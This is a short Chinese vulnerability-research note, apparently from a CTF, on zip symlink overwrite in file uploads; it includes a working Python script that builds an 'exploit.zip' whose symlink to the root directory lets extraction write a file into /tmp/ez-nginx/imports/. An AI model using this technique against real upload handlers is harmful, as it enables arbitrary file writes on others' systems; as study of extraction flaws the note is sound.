---
title: "软链接相关"
slug: qbep5soh5dygrii7
doc_id: 268073640
category: "漏洞研究"
path: "漏洞研究 / 文件上传"
created: 2026-05-01 03:41
updated: 2026-05-01 03:46
words: 758
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/qbep5soh5dygrii7
---
# 软链接覆写
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777606938721-9306aaf4-144b-4d7a-a1fb-00a02880f65e.png)

如果目标中调用了isUnixSymlink，并且对软链接的路径没有限制的话，我们可以通过软链接覆写，将文件写入我们想要的路径

```plain
import zipfile
import os

slink1_info = zipfile.ZipInfo("slink")
slink1_info.external_attr = 0o120000 << 16
slink1_target = b"/"

file_path_in_zip = "slink/tmp/ez-nginx/imports/status"
file_info = zipfile.ZipInfo(file_path_in_zip)
file_info.external_attr = 0o100644 << 16
with open("status", "rb") as f:
    file_content = f.read()

with zipfile.ZipFile("exploit.zip", "w") as zf:
	zf.writestr(slink1_info, slink1_target)
    zf.writestr(file_info, file_content)

print("exploit.zip created successfully!")
```

例如这里我们创建了一个slink的软链接，指向了根目录

再创建一个叫slink/tmp/ez-nginx/imports/status的文件

压缩上传

程序在解压的时候看到slink指向/，所以会将第二个文件解压缩到我们指定的目录中，也就是/tmp/ez-nginx/imports/
